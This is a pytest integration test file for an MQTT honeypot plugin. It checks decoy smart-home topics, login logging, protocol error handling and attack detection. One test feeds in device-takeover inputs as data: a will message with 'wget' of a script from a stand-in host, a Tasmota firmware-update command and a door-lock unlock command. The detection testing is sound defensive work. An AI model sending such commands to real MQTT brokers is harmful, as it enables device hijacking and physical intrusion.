import asyncio
import struct
import threading
from collections.abc import Callable
from typing import Any

import pytest
from paho.mqtt import publish as paho_publish
from paho.mqtt import subscribe as paho_subscribe
from paho.mqtt.client import Client as PahoClient
from paho.mqtt.client import MQTTv5, MQTTv31, MQTTv311
from paho.mqtt.enums import CallbackAPIVersion, MQTTProtocolVersion

from honeypot.telemetry.events import EventType
from tests.integration.conftest import PluginStarter, RunningPlugin

NO_DELAY: dict[str, Any] = {"failure_delay_seconds": 0}
# paho's helper has no type annotations.
subscribe_simple: Callable[..., Any] = paho_subscribe.simple
DECOY_TOPICS = {
    "home/livingroom/temperature",
    "home/livingroom/humidity",
    "home/garage/door",
    "tele/tasmota_5C2F1E/LWT",
    "tele/tasmota_5C2F1E/STATE",
    "stat/tasmota_5C2F1E/POWER",
    "zigbee2mqtt/bridge/state",
    "zigbee2mqtt/front_door_lock",
    "homeassistant/status",
}


async def in_thread(function: Callable[..., Any], *args: Any) -> Any:
    return await asyncio.wait_for(asyncio.to_thread(function, *args), 15)


# Raw packets, written independently of the honeypot's code


def varint(value: int) -> bytes:
    out = bytearray()
    while True:
        byte, value = value & 0x7F, value >> 7
        out.append(byte | (0x80 if value else 0))
        if not value:
            return bytes(out)


def text(value: str) -> bytes:
    raw = value.encode()
    return struct.pack(">H", len(raw)) + raw


def packet(first: int, body: bytes) -> bytes:
    return bytes([first]) + varint(len(body)) + body


def connect(
    client_id: str = "raw",
    *,
    level: int = 4,
    name: str = "MQTT",
    flags: int = 0x02,
    username: str | None = None,
    password: str | None = None,
    properties: bytes = b"",
    will: tuple[str, bytes] | None = None,
) -> bytes:
    if username is not None:
        flags |= 0x80
    if password is not None:
        flags |= 0x40
    if will is not None:
        flags |= 0x04
    body = text(name) + bytes([level, flags]) + struct.pack(">H", 60)
    if level == 5:
        body += varint(len(properties)) + properties
    body += text(client_id)
    if will is not None:
        if level == 5:
            body += b"\x00"
        body += text(will[0]) + struct.pack(">H", len(will[1])) + will[1]
    if username is not None:
        body += text(username)
    if password is not None:
        body += text(password)
    return packet(0x10, body)


def subscribe(packet_id: int, *filters: str, level: int = 4, options: int = 0) -> bytes:
    body = struct.pack(">H", packet_id) + (b"\x00" if level == 5 else b"")
    for topic_filter in filters:
        body += text(topic_filter) + bytes([options])
    return packet(0x82, body)


def publish(
    topic: str, payload: bytes, *, qos: int = 0, retain: bool = False, level: int = 4
) -> bytes:
    body = text(topic) + (struct.pack(">H", 7) if qos else b"")
    if level == 5:
        body += b"\x00"
    return packet(0x30 | qos << 1 | int(retain), body + payload)


class Client:
    def __init__(self, reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        self.reader = reader
        self.writer = writer

    @classmethod
    async def connect(cls, port: int) -> "Client":
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        return cls(reader, writer)

    async def send(self, data: bytes) -> None:
        self.writer.write(data)
        await self.writer.drain()

    async def packet(self) -> tuple[int, bytes]:
        first = (await asyncio.wait_for(self.reader.readexactly(1), 5))[0]
        length, shift = 0, 0
        while True:
            byte = (await self.reader.readexactly(1))[0]
            length |= (byte & 0x7F) << shift
            shift += 7
            if not byte & 0x80:
                break
        return first, await self.reader.readexactly(length)

    async def closed(self) -> bool:
        return await asyncio.wait_for(self.reader.read(), 5) == b""

    async def close(self) -> None:
        self.writer.close()
        await self.writer.wait_closed()

    async def login(self, data: bytes | None = None) -> bytes:
        await self.send(data or connect())
        first, body = await self.packet()
        assert first == 0x20
        return body


def topic_of(body: bytes) -> str:
    length = struct.unpack(">H", body[:2])[0]
    return body[2 : 2 + length].decode()


@pytest.fixture
async def mqtt(start_plugin: PluginStarter) -> RunningPlugin:
    return await start_plugin("mqtt", NO_DELAY)


# With a real client


async def test_open_broker_shows_its_devices(mqtt: RunningPlugin) -> None:
    def session() -> list[tuple[str, bytes, bool]]:
        messages = subscribe_simple(
            "#",
            hostname="127.0.0.1",
            port=mqtt.port(),
            msg_count=len(DECOY_TOPICS),
            client_id="scanner-1",
        )
        assert isinstance(messages, list)
        return [(message.topic, message.payload, message.retain) for message in messages]

    received = await in_thread(session)
    assert {topic for topic, _, _ in received} == DECOY_TOPICS
    assert all(retain for _, _, retain in received)
    assert ("stat/tasmota_5C2F1E/POWER", b"ON", True) in received
    await mqtt.flush()
    (attempt,) = mqtt.events(EventType.AUTHENTICATION_ATTEMPT)
    assert (attempt.data["method"], attempt.data["username"]) == ("anonymous", "")
    assert len(mqtt.events(EventType.AUTHENTICATION_SUCCESS)) == 1
    (client,) = mqtt.events(EventType.CLIENT_IDENTIFIED)
    assert client.data["software"] == "MQTT 3.1.1"
    assert client.data["detail"].startswith('client id "scanner-1"; keep alive 60 s')
    (enumerated,) = mqtt.events(EventType.SERVICE_ENUMERATED)
    assert enumerated.data["rule_id"] == "mqtt-subscribe-all"
    assert enumerated.data["resource"] == "#"
    commands = [event.data["command"] for event in mqtt.events(EventType.COMMAND_EXECUTED)]
    assert commands == ["SUBSCRIBE #"]


@pytest.mark.parametrize("protocol", [MQTTv31, MQTTv311, MQTTv5])
async def test_publish_and_receive_on_every_version(
    mqtt: RunningPlugin, protocol: MQTTProtocolVersion
) -> None:
    def session() -> list[tuple[str, bytes]]:
        received: list[tuple[str, bytes]] = []
        done = threading.Event()
        client = PahoClient(CallbackAPIVersion.VERSION2, client_id="bot-7", protocol=protocol)
        client.username_pw_set("admin", "admin")

        def on_message(_client: Any, _userdata: Any, message: Any) -> None:
            received.append((message.topic, message.payload))
            if len(received) == 3:
                done.set()

        client.on_message = on_message
        client.connect("127.0.0.1", mqtt.port())
        client.loop_start()
        client.subscribe("bots/#", qos=1)
        for qos in (0, 1, 2):
            client.publish(f"bots/{qos}", f"hello {qos}", qos=qos).wait_for_publish(5)
        assert done.wait(5)
        client.disconnect()
        client.loop_stop()
        return received

    received = await in_thread(session)
    assert sorted(received) == [
        ("bots/0", b"hello 0"),
        ("bots/1", b"hello 1"),
        ("bots/2", b"hello 2"),
    ]
    await mqtt.flush()
    (attempt,) = mqtt.events(EventType.AUTHENTICATION_ATTEMPT)
    assert (attempt.data["method"], attempt.data["username"], attempt.data["password"]) == (
        "password",
        "admin",
        "admin",
    )
    commands = [event.data["command"] for event in mqtt.events(EventType.COMMAND_EXECUTED)]
    assert commands == [
        "SUBSCRIBE bots/#",
        "PUBLISH bots/0 hello 0",
        "PUBLISH bots/1 hello 1",
        "PUBLISH bots/2 hello 2",
    ]
    version = {MQTTv31: "3.1", MQTTv311: "3.1.1", MQTTv5: "5.0"}[protocol]
    (client,) = mqtt.events(EventType.CLIENT_IDENTIFIED)
    assert client.data["software"] == f"MQTT {version}"


@pytest.mark.parametrize("protocol", [MQTTv311, MQTTv5])
async def test_logins_can_be_refused(
    start_plugin: PluginStarter, protocol: MQTTProtocolVersion
) -> None:
    mqtt = await start_plugin(
        "mqtt",
        {
            "credentials": [{"username": "sensor", "password": "s3cret"}],
            "allow_anonymous": False,
            **NO_DELAY,
        },
    )

    def session(password: str) -> int:
        result: list[int] = []
        connected = threading.Event()
        client = PahoClient(CallbackAPIVersion.VERSION2, protocol=protocol)
        client.username_pw_set("sensor", password)

        def on_connect(_c: Any, _u: Any, _f: Any, reason: Any, _p: Any) -> None:
            result.append(reason.value)
            connected.set()

        client.on_connect = on_connect
        client.connect("127.0.0.1", mqtt.port())
        client.loop_start()
        assert connected.wait(5)
        client.disconnect()
        client.loop_stop()
        return result[0]

    # paho reports the 3.1.1 return code 4 as the MQTT 5 reason code 134.
    assert await in_thread(session, "wrong") == 134
    assert await in_thread(session, "s3cret") == 0
    await mqtt.flush()
    attempts = mqtt.events(EventType.AUTHENTICATION_ATTEMPT)
    assert [attempt.data["password"] for attempt in attempts] == ["wrong", "s3cret"]
    assert len(mqtt.events(EventType.AUTHENTICATION_SUCCESS)) == 1


async def test_anonymous_clients_can_be_refused(start_plugin: PluginStarter) -> None:
    mqtt = await start_plugin("mqtt", {"allow_anonymous": False, "credentials": [], **NO_DELAY})
    client = await Client.connect(mqtt.port())
    assert await client.login() == b"\x00\x05"
    assert await client.closed()
    await client.close()
    client = await Client.connect(mqtt.port())
    assert await client.login(connect(username="u", password="p")) == b"\x00\x04"
    await client.close()
    client = await Client.connect(mqtt.port())
    assert await client.login(connect(level=5)) == b"\x00\x87\x00"
    await client.close()


async def test_messages_are_never_passed_between_clients(mqtt: RunningPlugin) -> None:
    def session() -> list[str]:
        paho_publish.single(
            "relay/cmd", "attack 203.0.113.9", retain=True, hostname="127.0.0.1", port=mqtt.port()
        )
        messages = subscribe_simple(
            "#", hostname="127.0.0.1", port=mqtt.port(), msg_count=len(DECOY_TOPICS)
        )
        assert isinstance(messages, list)
        return [message.topic for message in messages]

    topics = await in_thread(session)
    assert "relay/cmd" not in topics
    assert set(topics) == DECOY_TOPICS


# With raw packets


async def test_retained_messages_last_for_the_connection(mqtt: RunningPlugin) -> None:
    client = await Client.connect(mqtt.port())
    assert await client.login() == b"\x00\x00"
    await client.send(publish("mine/state", b"on", retain=True))
    await client.send(publish("home/garage/door", b"open", retain=True))
    await client.send(publish("home/livingroom/humidity", b"", retain=True))
    await client.send(subscribe(1, "mine/#", "home/+/door", "home/livingroom/humidity"))
    first, body = await client.packet()
    assert (first, body) == (0x90, b"\x00\x01\x00\x00\x00")
    delivered = {}
    for _ in range(2):
        first, body = await client.packet()
        assert first == 0x31  # PUBLISH, QoS 0, retained
        delivered[topic_of(body)] = body[2 + len(topic_of(body)) :]
    assert delivered == {"mine/state": b"on", "home/garage/door": b"open"}
    await client.close()


async def test_broker_information_topics(mqtt: RunningPlugin) -> None:
    client = await Client.connect(mqtt.port())
    await client.login()
    await client.send(subscribe(1, "$SYS/broker/+"))
    await client.packet()
    payloads = {}
    for _ in range(2):
        _, body = await client.packet()
        payloads[topic_of(body)] = body[2 + len(topic_of(body)) :]
    assert payloads["$SYS/broker/version"] == b"mosquitto version 2.0.18"
    assert payloads["$SYS/broker/uptime"].endswith(b" seconds")
    await client.close()
    await mqtt.flush()
    (enumerated,) = mqtt.events(EventType.SERVICE_ENUMERATED)
    assert enumerated.data["rule_id"] == "mqtt-sys-topics"


async def test_subscription_failures(start_plugin: PluginStarter) -> None:
    mqtt = await start_plugin("mqtt", {"max_subscriptions": 2})
    client = await Client.connect(mqtt.port())
    await client.login()
    await client.send(subscribe(4, "a/#/b", "a/b+", "x", "y", "z", "x"))
    assert await client.packet() == (0x90, b"\x00\x04" + bytes([0x80, 0x80, 0, 0, 0x80, 0]))
    await client.close()
    client = await Client.connect(mqtt.port())
    await client.login(connect(level=5))
    await client.send(subscribe(5, "a/#/b", "ok", level=5))
    assert await client.packet() == (0x90, b"\x00\x05\x00" + bytes([0x8F, 0]))
    await client.send(packet(0xA2, b"\x00\x06\x00" + text("ok") + text("never")))
    assert await client.packet() == (0xB0, b"\x00\x06\x00" + bytes([0x00, 0x11]))
    await client.close()


async def test_version_5_client_without_an_id_is_given_one(mqtt: RunningPlugin) -> None:
    client = await Client.connect(mqtt.port())
    body = await client.login(connect("", level=5))
    assert body[:2] == b"\x00\x00"
    assert body[3] == 0x12
    assert body[6:].startswith(b"auto-")
    await client.close()
    client = await Client.connect(mqtt.port())
    assert await client.login(connect("", flags=0)) == b"\x00\x02"
    await client.close()


async def test_device_takeover_is_recognised(mqtt: RunningPlugin) -> None:
    client = await Client.connect(mqtt.port())
    await client.login(connect(will=("tele/x/LWT", b"wget http://203.0.113.9/w.sh")))
    await client.send(
        publish("cmnd/tasmota_5C2F1E/Backlog", b"OtaUrl http://203.0.113.9/fw.bin; Upgrade 1")
    )
    await client.send(publish("zigbee2mqtt/front_door_lock/set", b'{"state":"UNLOCK"}'))
    await client.send(packet(0xC0, b""))
    assert await client.packet() == (0xD0, b"")
    await client.close()
    await mqtt.flush()
    found = {event.data["rule_id"]: event.data for event in mqtt.events(EventType.EXPLOIT_ATTEMPT)}
    assert set(found) == {"mqtt-download-command", "mqtt-device-command", "mqtt-firmware-update"}
    assert found["mqtt-download-command"]["evidence"] == "tele/x/LWT wget http://203.0.113.9/w.sh"
    assert "Tasmota" in found["mqtt-device-command"]["description"]
    commands = [event.data["command"] for event in mqtt.events(EventType.COMMAND_EXECUTED)]
    assert commands[0] == "WILL tele/x/LWT wget http://203.0.113.9/w.sh"


async def test_large_messages_are_recorded_as_files(mqtt: RunningPlugin) -> None:
    client = await Client.connect(mqtt.port())
    await client.login()
    await client.send(publish("firmware/blob", b"\x7fELF" + b"\xff" * 4000, qos=1))
    assert await client.packet() == (0x40, b"\x00\x07")
    await client.close()
    await mqtt.flush()
    (upload,) = mqtt.events(EventType.FILE_UPLOADED)
    assert (upload.data["filename"], upload.data["size"]) == ("firmware/blob", 4004)
    (command,) = mqtt.events(EventType.COMMAND_EXECUTED)
    assert command.data["command"].startswith("PUBLISH firmware/blob <4004 bytes: 7f454c46")


async def test_qos_2_flow(mqtt: RunningPlugin) -> None:
    client = await Client.connect(mqtt.port())
    await client.login(connect(level=5))
    await client.send(publish("a", b"x", qos=2, level=5))
    assert await client.packet() == (0x50, b"\x00\x07")
    await client.send(packet(0x62, b"\x00\x07"))
    assert await client.packet() == (0x70, b"\x00\x07")
    await client.send(packet(0x62, b"\x00\x09"))
    assert await client.packet() == (0x70, b"\x00\x09\x92")
    await client.close()


@pytest.mark.parametrize(
    ("data", "reason", "reply"),
    [
        (b"GET / HTTP/1.1\r\n\r\n", "mqtt_expected_connect", b""),
        (connect(level=6), "mqtt_unsupported_protocol", b"\x20\x02\x00\x01"),
        (connect(name="MQTT", level=3), "mqtt_unsupported_protocol", b"\x20\x02\x00\x01"),
        (connect(flags=0x03), "mqtt_malformed_packet", b""),
        (
            packet(0x10, text("MQTT") + b"\x04\x02\x00\x3c" + b"\x00\x02\xff\xfe"),
            "mqtt_malformed_packet",
            b"",
        ),
        (b"\x10\xff\xff\xff\xff\x7f", "mqtt_malformed_packet", b""),
        (b"\x10\xff\xff\x7f", "mqtt_packet_too_large", b""),
        (
            connect(level=5, properties=b"\x15" + text("SCRAM-SHA-1")),
            "mqtt_enhanced_authentication",
            b"\x20\x03\x00\x8c\x00",
        ),
    ],
)
async def test_bad_connects(mqtt: RunningPlugin, data: bytes, reason: str, reply: bytes) -> None:
    client = await Client.connect(mqtt.port())
    await client.send(data)
    assert await asyncio.wait_for(client.reader.read(), 5) == reply
    await client.close()
    await mqtt.flush()
    (violation,) = mqtt.events(EventType.PROTOCOL_VIOLATION)
    assert violation.data["reason"] == reason
    if reason == "mqtt_expected_connect":
        assert violation.data["raw_preview"] == data.hex()


@pytest.mark.parametrize(
    ("data", "reason", "code"),
    [
        (packet(0x20, b"\x00\x00"), "mqtt_unexpected_packet", 0x82),
        (packet(0xF0, b"\x00"), "mqtt_unexpected_packet", 0x82),
        (packet(0x80, b"\x00\x01" + text("a") + b"\x00"), "mqtt_malformed_packet", 0x81),
        (packet(0x82, b"\x00\x01\x00"), "mqtt_protocol_error", 0x82),
        (publish("a/+", b"x", level=5), "mqtt_protocol_error", 0x90),
        (packet(0x30, text("a") + b"\x03\x23\x00\x01"), "mqtt_protocol_error", 0x94),
        (packet(0x36, text("a") + b"\x00\x01\x00"), "mqtt_malformed_packet", 0x81),
        (packet(0x30, text("a") + b"\x02\x7f\x00"), "mqtt_malformed_packet", 0x81),
    ],
)
async def test_bad_packets_after_connect(
    mqtt: RunningPlugin, data: bytes, reason: str, code: int
) -> None:
    client = await Client.connect(mqtt.port())
    await client.login(connect(level=5))
    await client.send(data)
    assert await client.packet() == (0xE0, bytes([code]))
    assert await client.closed()
    await client.close()
    await mqtt.flush()
    (violation,) = mqtt.events(EventType.PROTOCOL_VIOLATION)
    assert violation.data["reason"] == reason


async def test_version_3_clients_are_closed_without_a_reason(mqtt: RunningPlugin) -> None:
    client = await Client.connect(mqtt.port())
    await client.login()
    await client.send(publish("a/#", b"x"))
    assert await client.closed()
    await client.close()
